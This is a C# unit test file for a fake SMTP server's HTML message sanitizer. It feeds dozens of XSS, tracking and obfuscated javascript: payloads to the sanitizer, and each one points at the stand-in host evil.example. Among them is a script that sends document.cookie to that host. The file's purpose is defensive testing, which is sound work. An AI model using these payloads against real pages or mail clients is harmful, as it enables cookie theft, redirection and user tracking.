using System;
using AwesomeAssertions;
using Huherko.FakeSmtp.Server.Html;
using Xunit;

namespace Huherko.FakeSmtp.Tests.Server.Html
{
    /// <summary>
    /// Etap 10c (ADR-011, ADR-029): sanitizacja HTML wiadomości po stronie serwera. Każdy wektor wskazuje na
    /// evil.example: po sanitizacji ta domena nie może wystąpić w wyniku, a wynik musi być oznaczony jako zmieniony.
    /// </summary>
    public class MessageHtmlSanitizerTests
    {
        private const string MessageId = "0b7a7d8e-1c1f-4d5e-9b3a-2f6c1e0d9a11";

        private static string ResolveCid(string cid) =>
            cid == "logo@x" ? $"api/Messages/{MessageId}/part/part-2/content" : null;

        [Theory]
        [InlineData("<script src=\"http://evil.example/a.js\"></script>")]
        [InlineData("<script>fetch('http://evil.example/'+document.cookie)</script>")]
        [InlineData("<SCRIPT>new Image().src='http://evil.example/'</SCRIPT>")]
        [InlineData("<iframe src=\"http://evil.example/\"></iframe>")]
        [InlineData("<iframe srcdoc=\"&lt;script&gt;parent.location='http://evil.example'&lt;/script&gt;\"></iframe>")]
        [InlineData("<frameset><frame src=\"http://evil.example/\"></frameset>")]
        [InlineData("<object data=\"http://evil.example/x.swf\"></object>")]
        [InlineData("<embed src=\"http://evil.example/x.swf\">")]
        [InlineData("<form action=\"http://evil.example/login\"><input name=p></form>")]
        [InlineData("<button formaction=\"http://evil.example/\">Go</button>")]
        [InlineData("<img src=\"x\" onerror=\"location='http://evil.example/'\">")]
        [InlineData("<body onload=\"location='http://evil.example/'\">hi</body>")]
        [InlineData("<div ONMOUSEOVER=\"location='http://evil.example/'\">hi</div>")]
        [InlineData("<img src=\"http://evil.example/track.gif\">")]
        [InlineData("<img src=\"https://evil.example/track.gif\">")]
        [InlineData("<img src=\"//evil.example/track.gif\">")]
        [InlineData("<img src=\" http://evil.example/track.gif\">")]
        [InlineData("<img srcset=\"http://evil.example/a.png 2x\">")]
        [InlineData("<table background=\"http://evil.example/bg.png\"><tr><td>x</td></tr></table>")]
        [InlineData("<td background=\"http://evil.example/bg.png\">x</td>")]
        [InlineData("<div style=\"background:url(http://evil.example/bg.png)\">x</div>")]
        [InlineData("<div style=\"background-image: URL( 'https://evil.example/bg.png' )\">x</div>")]
        [InlineData("<div style=\"background:url(&quot;http://evil.example/bg.png&quot;)\">x</div>")]
        [InlineData("<div style=\"background:\\75rl(http://evil.example/bg.png)\">x</div>")]
        [InlineData("<div style=\"background:url(\\68ttp://evil.example/bg.png)\">x</div>")]
        [InlineData("<div style=\"background-image:image-set('http://evil.example/a.png' 1x)\">x</div>")]
        [InlineData("<style>body{background:url(http://evil.example/bg.png)}</style>")]
        [InlineData("<style>@import url(http://evil.example/x.css);</style>")]
        [InlineData("<style>@import 'http://evil.example/x.css';</style>")]
        [InlineData("<style>@font-face{font-family:x;src:url(https://evil.example/f.woff)}</style>")]
        [InlineData("<style>li{list-style-image:url(http://evil.example/a.png)}</style>")]
        [InlineData("<link rel=\"stylesheet\" href=\"http://evil.example/x.css\">")]
        [InlineData("<link rel=\"dns-prefetch\" href=\"//evil.example\">")]
        [InlineData("<meta http-equiv=\"refresh\" content=\"0;url=http://evil.example/\">")]
        [InlineData("<base href=\"http://evil.example/\">")]
        [InlineData("<svg><image href=\"http://evil.example/a.png\"/></svg>")]
        [InlineData("<svg onload=\"location='http://evil.example'\"></svg>")]
        [InlineData("<math><mtext><a href=\"http://evil.example\">x</a></mtext></math>")]
        [InlineData("<video poster=\"http://evil.example/p.png\" src=\"http://evil.example/v.mp4\"></video>")]
        [InlineData("<audio src=\"http://evil.example/a.mp3\" autoplay></audio>")]
        [InlineData("<picture><source srcset=\"http://evil.example/a.webp\"><img alt=x></picture>")]
        [InlineData("<a href=\"javascript:location='http://evil.example'\">x</a>")]
        [InlineData("<a href=\"JaVaScRiPt:location='http://evil.example'\">x</a>")]
        [InlineData("<a href=\"jav&#x61;script:location='http://evil.example'\">x</a>")]
        [InlineData("<a href=\"java\tscript:location='http://evil.example'\">x</a>")]
        [InlineData("<a href=\"data:text/html,<script>location='http://evil.example'</script>\">x</a>")]
        [InlineData("<a href=\"vbscript:msgbox('http://evil.example')\">x</a>")]
        [InlineData("<a href=\"https://ok.example\" ping=\"http://evil.example/ping\">x</a>")]
        [InlineData("<input type=\"image\" src=\"http://evil.example/a.png\">")]
        [InlineData("<svg:script xmlns:svg=\"http://www.w3.org/2000/svg\">location='http://evil.example'</svg:script>")]
        public void DangerousConstructs_AreRemoved(string html)
        {
            var result = MessageHtmlSanitizer.Sanitize($"<html><body><p>keep-me</p>{html}</body></html>", ResolveCid);

            result.Html.Should().NotContainEquivalentOf("evil.example");
            result.Html.Should().NotContainEquivalentOf("<script");
            result.Html.Should().NotContainEquivalentOf("javascript:");
            result.Modified.Should().BeTrue();
            result.Removed.Should().NotBeEmpty();
        }

        [Fact]
        public void TypicalNewsletterHtml_IsKeptAndNotMarkedAsModified()
        {
            const string html =
                "<html><head><meta charset=\"utf-8\"><meta name=\"color-scheme\" content=\"light dark\"><title>T</title>" +
                "<style>.btn{color:#fff;background-color:#336699} @media (prefers-color-scheme: dark){body{background:#000}}</style></head>" +
                "<body style=\"margin:0\"><table width=\"600\" cellpadding=\"0\" align=\"center\"><tr><td class=\"btn\" bgcolor=\"#336699\">" +
                "<a href=\"https://example.com/confirm?x=1&amp;y=2\" target=\"_blank\">Confirm</a> " +
                "<a href=\"mailto:help@example.com\">Help</a> <a href=\"#top\">Top</a></td></tr></table>" +
                "<img src=\"data:image/png;base64,iVBORw0KGgo=\" alt=\"inline\"></body></html>";

            var result = MessageHtmlSanitizer.Sanitize(html, ResolveCid);

            result.Modified.Should().BeFalse(string.Join(", ", result.Removed));
            result.Html.Should().Contain("href=\"https://example.com/confirm?x=1&amp;y=2\"");
            result.Html.Should().Contain("href=\"mailto:help@example.com\"");
            result.Html.Should().Contain("prefers-color-scheme: dark");
            result.Html.Should().Contain("bgcolor=\"#336699\"");
            result.Html.Should().Contain("src=\"data:image/png;base64,iVBORw0KGgo=\"");
            result.Html.Should().Contain("style=\"margin:0\"");
        }

        [Fact]
        public void CidReferences_AreRewrittenToPartsOfTheSameMessage_InImgBackgroundAndCss()
        {
            const string html =
                "<html><body><img src=\"cid:logo@x\"><td background=\"cid:logo@x\">a</td>" +
                "<div style=\"background:url(cid:logo@x)\">b</div><img src=\"cid:missing\"></body></html>";

            var result = MessageHtmlSanitizer.Sanitize(html, ResolveCid);

            string partUrl = $"api/Messages/{MessageId}/part/part-2/content";
            result.Html.Should().Contain($"<img src=\"{partUrl}\">");
            result.Html.Should().Contain($"background=\"{partUrl}\"");
            result.Html.Should().Contain($"url(&quot;{partUrl}&quot;)");
            result.Html.Should().NotContain("cid:missing");
        }

        [Fact]
        public void CidReference_ResolvedToEmbeddedImage_IsKept()
        {
            var result = MessageHtmlSanitizer.Sanitize("<img src=\"cid:a\"><img src=\"cid:b\">",
                cid => cid == "a" ? "data:image/png;base64,AAAA" : "data:text/html;base64,PHNjcmlwdD4=");

            result.Html.Should().Contain("<img src=\"data:image/png;base64,AAAA\">");
            result.Html.Should().NotContain("data:text/html");
        }

        [Fact]
        public void ImageUrl_PointingToApiOfAnotherShape_IsRemoved()
        {
            var result = MessageHtmlSanitizer.Sanitize("<img src=\"api/server\"><img src=\"api/Messages/../admin/users\">", ResolveCid);

            result.Html.Should().NotContain("api/server");
            result.Html.Should().NotContain("admin/users");
        }

        [Fact]
        public void Form_IsUnwrapped_ContentStays()
        {
            var result = MessageHtmlSanitizer.Sanitize("<form action=\"https://x.example\"><label>Name</label><input name=\"n\"></form>", ResolveCid);

            result.Html.Should().NotContain("<form");
            result.Html.Should().NotContain("x.example");
            result.Html.Should().Contain("<label>Name</label>");
            result.Modified.Should().BeTrue();
        }

        [Fact]
        public void UnknownElements_AreUnwrapped_WithoutWarning()
        {
            var result = MessageHtmlSanitizer.Sanitize("<p>a<o:p>b</o:p><custom-el data-x=\"1\">c</custom-el></p>", ResolveCid);

            result.Html.Should().Be("<p>abc</p>");
            result.Modified.Should().BeFalse();
        }

        [Fact]
        public void Comments_AreRemoved()
        {
            var result = MessageHtmlSanitizer.Sanitize("<p>a<!--[if mso]><v:rect src=\"http://evil.example\"/><![endif]-->b</p>", ResolveCid);

            result.Html.Should().Be("<p>ab</p>");
        }

        [Fact]
        public void StyleElement_CannotBreakOutOfItself()
        {
            var result = MessageHtmlSanitizer.Sanitize("<style>p{color:red}</style><p>x</p>", ResolveCid);

            result.Html.Should().Contain("<style>p{color:red}</style>");
            result.Modified.Should().BeFalse();
        }

        [Fact]
        public void TargetOtherThanBlank_IsForcedToBlank()
        {
            var result = MessageHtmlSanitizer.Sanitize("<a href=\"https://ok.example\" target=\"_top\">x</a>", ResolveCid);

            result.Html.Should().Contain("target=\"_blank\"");
        }

        [Fact]
        public void EmptyInput_ReturnsEmpty()
        {
            MessageHtmlSanitizer.Sanitize("", ResolveCid).Html.Should().BeEmpty();
            MessageHtmlSanitizer.Sanitize(null, ResolveCid).Html.Should().BeEmpty();
        }
    }
}
